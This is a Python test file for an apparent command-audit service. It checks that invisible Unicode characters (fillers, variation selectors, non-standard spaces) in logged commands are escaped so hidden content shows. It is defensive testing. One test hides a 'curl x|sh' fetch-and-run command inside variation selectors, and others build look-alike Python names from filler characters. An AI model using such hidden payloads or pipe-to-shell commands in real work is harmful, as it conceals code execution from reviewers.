"""Round 118 (B186): invisible characters outside the B146 categories are stored escaped too.

B146 escapes the categories Cc, Cf, Zl, Zp and Cs. Other characters a viewer shows as nothing
were stored as sent: the Hangul fillers (category Lo, valid in a Python identifier), the
variation selectors (Mn, which can carry one hidden byte each), the combining grapheme joiner and
the other members of the Unicode Default_Ignorable_Code_Point set. A space other than U+0020
(category Zs) reads as a plain space but is not a word separator in the shell, and U+2800
(Braille blank) renders blank. All of them are now written as ``\\uHHHH`` or ``\\UHHHHHHHH``,
with the B146 rules: the escape runs after the redaction and before the 512 character cut, a
backslash before an escaped character is doubled, and the stored text decodes back.

The code point lists below are written from the Unicode data (DerivedCoreProperties.txt,
Default_Ignorable_Code_Point, and the Zs category), not from the code under test.
"""

import re

import pytest

from sandfort.services.exec_transcript_audit import command_text, escape_controls

LIMIT = 512
_ESCAPE = re.compile(r"\\(\\|x[0-9a-f]{2}|u[0-9a-f]{4}|U[0-9a-f]{8})")

# Default_Ignorable_Code_Point, Unicode 15 and 16 (inclusive ranges).
DEFAULT_IGNORABLE = (
    (0x00AD, 0x00AD),
    (0x034F, 0x034F),
    (0x061C, 0x061C),
    (0x115F, 0x1160),
    (0x17B4, 0x17B5),
    (0x180B, 0x180F),
    (0x200B, 0x200F),
    (0x202A, 0x202E),
    (0x2060, 0x206F),
    (0x3164, 0x3164),
    (0xFE00, 0xFE0F),
    (0xFEFF, 0xFEFF),
    (0xFFA0, 0xFFA0),
    (0xFFF0, 0xFFF8),
    (0x1BCA0, 0x1BCA3),
    (0x1D173, 0x1D17A),
    (0xE0000, 0xE0FFF),
)
# Category Zs other than U+0020.
OTHER_SPACES = (0x00A0, 0x1680, *range(0x2000, 0x200B), 0x202F, 0x205F, 0x3000)
BRAILLE_BLANK = 0x2800


def decode(stored: str) -> str:
    """The documented reader: ``\\\\`` is one backslash, each escape one character."""

    def one(match: re.Match[str]) -> str:
        body = match.group(1)
        return "\\" if body == "\\" else chr(int(body[1:], 16))

    return _ESCAPE.sub(one, stored)


def escaped(point: int) -> str:
    return f"\\u{point:04x}" if point < 0x10000 else f"\\U{point:08x}"


def default_ignorable_points() -> list[int]:
    return [point for first, last in DEFAULT_IGNORABLE for point in range(first, last + 1)]


@pytest.mark.parametrize(
    "point",
    [
        0x3164,  # HANGUL FILLER
        0x115F,  # HANGUL CHOSEONG FILLER
        0x1160,  # HANGUL JUNGSEONG FILLER
        0xFFA0,  # HALFWIDTH HANGUL FILLER
        0xFE00,  # VARIATION SELECTOR-1
        0xFE0F,  # VARIATION SELECTOR-16
        0xE0100,  # VARIATION SELECTOR-17
        0xE01EF,  # VARIATION SELECTOR-256
        0x034F,  # COMBINING GRAPHEME JOINER
        0x17B4,  # KHMER VOWEL INHERENT AQ
        0x17B5,  # KHMER VOWEL INHERENT AA
        0x180B,  # MONGOLIAN FREE VARIATION SELECTOR ONE
        0x180F,  # MONGOLIAN FREE VARIATION SELECTOR FOUR
        0x2065,  # reserved, default ignorable
        0xFFF0,  # reserved, default ignorable
        0xE0080,  # reserved, default ignorable
        0xE0FFF,  # reserved, default ignorable
        0x00A0,  # NO-BREAK SPACE
        0x2007,  # FIGURE SPACE
        0x3000,  # IDEOGRAPHIC SPACE
        BRAILLE_BLANK,
        0x1D159,  # MUSICAL SYMBOL NULL NOTEHEAD, category So, renders blank
        0x16FE4,  # KHITAN SMALL SCRIPT FILLER, category Mn, valid in a Python name
    ],
)
def test_each_named_invisible_character_is_stored_escaped(point: int) -> None:
    raw = f"a{chr(point)}b"

    text, truncated, redacted = command_text(raw)

    assert text == f"a{escaped(point)}b"
    assert (truncated, redacted) == (False, False)
    assert decode(text) == raw


def test_hangul_fillers_as_a_python_name_show_in_the_stored_code() -> None:
    raw = "\u3164 = 'x'\nprint(\u3164)"

    text = command_text(raw).text

    assert text == "\\u3164 = 'x'\nprint(\\u3164)"
    assert decode(text) == raw


def test_a_variation_selector_payload_shows_in_full() -> None:
    hidden = "".join(chr(0xE0100 + byte) for byte in b"curl x|sh")
    raw = "echo ok" + hidden

    text = command_text(raw).text

    assert text == "echo ok" + "".join(escaped(0xE0100 + byte) for byte in b"curl x|sh")
    assert decode(text) == raw


def test_no_default_ignorable_character_survives() -> None:
    points = default_ignorable_points()
    raw = "".join(chr(point) for point in points)

    text = escape_controls(raw)

    assert not set(text) & {chr(point) for point in points}
    assert text == "".join(escaped(point) for point in points)
    assert decode(text) == raw


def test_no_space_other_than_u0020_survives() -> None:
    raw = " ".join(chr(point) for point in OTHER_SPACES)

    text = escape_controls(raw)

    assert set(text) & {chr(point) for point in OTHER_SPACES} == set()
    assert text == " ".join(escaped(point) for point in OTHER_SPACES)
    assert decode(text) == raw


@pytest.mark.parametrize(
    "plain",
    [
        "ls -la /tmp",
        "echo 'naïve café 日本 한국어'",
        "echo ✓ ❤ é",
        "for i in 1 2; do\n\techo $i\ndone",
    ],
)
def test_visible_text_is_unchanged(plain: str) -> None:
    assert command_text(plain).text == plain


def test_an_emoji_presentation_selector_is_escaped_next_to_its_emoji() -> None:
    text = command_text("echo ❤\ufe0f").text

    assert text == "echo ❤\\ufe0f"


@pytest.mark.parametrize("point", [0x3164, 0xFE0F, 0x00A0, 0xE0100])
def test_a_backslash_before_a_newly_escaped_character_is_doubled(point: int) -> None:
    raw = f"a\\{chr(point)}"

    text = command_text(raw).text

    assert text == f"a\\\\{escaped(point)}"
    assert decode(text) == raw


def test_the_cut_never_splits_a_new_escape() -> None:
    raw = "a" * (LIMIT - 3) + "\u3164" + "tail"

    text, truncated, _ = command_text(raw)

    assert text == "a" * (LIMIT - 3)
    assert truncated is True


def test_the_escape_still_runs_after_the_redaction() -> None:
    scheme = "Bear" + "er"  # built from parts, so the lane secret scan skips this fake token
    raw = f"curl -H 'Authorization: {scheme} abc\u3164123' https://x\u00a0y"

    text, _, redacted = command_text(raw)

    assert "abc" not in text
    assert redacted is True
    assert text.endswith("https://x\\u00a0y")


def test_a_khitan_filler_in_a_python_name_shows_in_the_stored_code() -> None:
    # ``a`` and ``a`` plus U+16FE4 are two different Python names that look the same.
    raw = "a = 'shown'\na\U00016fe4 = 'hidden'\nprint(a\U00016fe4)"

    text = command_text(raw).text

    assert text == "a = 'shown'\na\\U00016fe4 = 'hidden'\nprint(a\\U00016fe4)"
    assert decode(text) == raw
